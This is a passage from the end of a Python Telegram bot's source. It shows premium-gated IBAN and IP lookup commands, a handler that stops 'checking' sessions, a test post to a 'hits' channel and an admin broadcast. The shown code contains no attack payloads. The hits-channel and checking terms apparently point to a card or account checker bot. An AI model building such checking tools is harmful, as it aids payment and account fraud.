        await status_msg.edit(premium_emoji(f"❌ Tɪᴍᴇᴏᴜᴛ ᴡʜɪʟᴇ ʟᴏᴏᴋɪɴɢ ᴜᴘ <code>{ip_address}</code>"), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/iban'))
async def iban_lookup(event):
    user_id = event.sender_id
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ Aᴄᴄᴇss Dᴇɴɪᴇᴅ\n\nOɴʟʏ ᴘʀᴇᴍɪᴜᴍ ᴜsᴇʀs ᴄᴀɴ ᴜsᴇ ᴛʜɪs."), parse_mode='html')
        return
    data = event.raw_text[6:].strip()
    if not data:
        await event.reply(premium_emoji("📝 Usᴀɢᴇ: <code>/iban &lt;IBAN&gt;</code>"), parse_mode='html')
        return
    iban_pattern = r'([A-Z]{2}[ ]?[0-9]{2})(?=(?:[ ]?[A-Z0-9]){9,30}$)((?:[ ]?[A-Z0-9]{3,5}){2,7})([ ]?[A-Z0-9]{1,3})?'
    iban_match = re.search(iban_pattern, data)
    if not iban_match:
        await event.reply(premium_emoji("❌ Iɴᴠᴀʟɪᴅ IBAN!"), parse_mode='html')
        return
    iban = iban_match.group(0).replace(' ', '')
    status_msg = await event.reply(premium_emoji(f"🔄 Cʜᴇᴄᴋɪɴɢ <code>{iban}</code>..."), parse_mode='html')
    try:
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://openiban.com/validate/{iban}?getBIC=true&validateBankCode=true") as resp:
                if resp.status != 200:
                    await status_msg.edit(premium_emoji("❌ Gᴇɴᴇʀᴀʟ Sᴇʀᴠᴇʀ Eʀʀᴏʀ!"), parse_mode='html')
                    return
                data = await resp.json()
                if not data.get('valid'):
                    messages = data.get('messages', [])
                    error_msg = ', '.join(messages) if messages else "Tʜɪs IBAN ɪsɴ'ᴛ Vᴀʟɪᴅ"
                    await status_msg.edit(premium_emoji(f"❌ {error_msg}!"), parse_mode='html')
                    return
                bank_data = data.get('bankData', {})
                bank_name = bank_data.get('name', 'N/A')
                bank_code = bank_data.get('bankCode', 'N/A')
                bic = bank_data.get('bic', 'N/A')
                messages = ', '.join(data.get('messages', ['Valid IBAN']))
                result = f"""∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼
    IBAN Lᴏᴏᴋᴜᴘ  
∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼
💡 <b>IBAN</b> ↯ <code>{iban}</code>
💡 <b>Mᴇssᴀɢᴇs</b> ↯ <i>{messages}</i>
∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼
🏦 <b>Bᴀɴᴋ</b> ↯ <i>{bank_name}</i>
🔢 <b>Bᴀɴᴋ Cᴏᴅᴇ</b> ↯ <i>{bank_code}</i>
🔑 <b>BIC</b> ↯ <i>{bic}</i>
∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼∼"""
                await status_msg.edit(premium_emoji(result), parse_mode='html')
    except asyncio.TimeoutError:
        await status_msg.edit(premium_emoji("❌ Tɪᴍᴇᴏᴜᴛ ᴡʜɪʟᴇ ᴄʜᴇᴄᴋɪɴɢ IBAN"), parse_mode='html')
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Eʀʀᴏʀ: {e}"), parse_mode='html')

@bot.on(events.CallbackQuery(pattern=rb"stop_(\d+)"))
async def stop_handler(event):
    match = event.pattern_match
    user_id = int(match.group(1).decode())
    message_id = event.message_id
    session_key = f"{user_id}_{message_id}"
    if session_key in active_sessions:
        del active_sessions[session_key]
        await event.answer(" Sᴛᴏᴘᴘᴇᴅ", alert=True)
        await event.edit(premium_emoji("🛑 Cʜᴇᴄᴋɪɴɢ sᴛᴏᴘᴘᴇᴅ ʙʏ ᴜsᴇʀ."), parse_mode='html')

@bot.on(events.NewMessage(pattern='/tux'))
async def test_private_channel(event):
    try:
        await bot.send_message(
            HITS_CHANNEL_ID,
            "✅ <b> Channel Test Successful!</b>\n\n",
            parse_mode="html"
        )
        await event.reply("✅ Message successfully sent to channel.")
    except Exception as e:
        await event.reply(f"❌ Error:\n<code>{e}</code>", parse_mode="html")

@bot.on(events.NewMessage(pattern='/broadcast'))
async def broadcast_message(event):
    user_id = event.sender_id
    if user_id not in ADMIN_ID:
        return
    if not event.is_reply:
        await event.reply(premium_emoji("❌ Rᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇssᴀɢᴇ ᴛᴏ ʙʀᴏᴀᴅᴄᴀsᴛ."), parse_mode='html')
        return
    users = load_users()
    if not users:
        await event.reply(premium_emoji("❌ Nᴏ ᴜsᴇʀs ғᴏᴜɴᴅ."), parse_mode='html')
        return
    reply_msg = await event.get_reply_message()
    sent = 0
    failed = 0
    updated_users = []
    status_msg = await event.reply(
        premium_emoji(f"📢 Sᴛᴀʀᴛɪɴɢ Bʀᴏᴀᴅᴄᴀsᴛ...\n👥 Tᴏᴛᴀʟ Usᴇʀs: {len(users)}"),
        parse_mode='html'
    )
    for uid in users:
        try:
            uid = int(uid)
            await bot.send_message(uid, reply_msg)
            sent += 1
            updated_users.append(str(uid))
            await asyncio.sleep(0.05)
        except Exception as e:
            failed += 1
    async with aiofiles.open(USERS_FILE, "w") as f:
        for uid in updated_users:
            await f.write(f"{uid}\n")
    await status_msg.edit(
        premium_emoji(
            f"✅ Bʀᴏᴀᴅᴄᴀsᴛ Cᴏᴍᴘʟᴇᴛᴇ!\n\n"
            f"✅ Sᴇɴᴛ: {sent}\n"
            f"❌ Fᴀɪʟᴇᴅ/Blocked: {failed}"
        ),
        parse_mode='html'
    )

# ============ RUN BOT ============
print("✅ Bᴏᴛ sᴛᴀʀᴛᴇᴅ sᴜᴄᴄᴇssғᴜʟʟʏ!")
bot.run_until_disconnected()
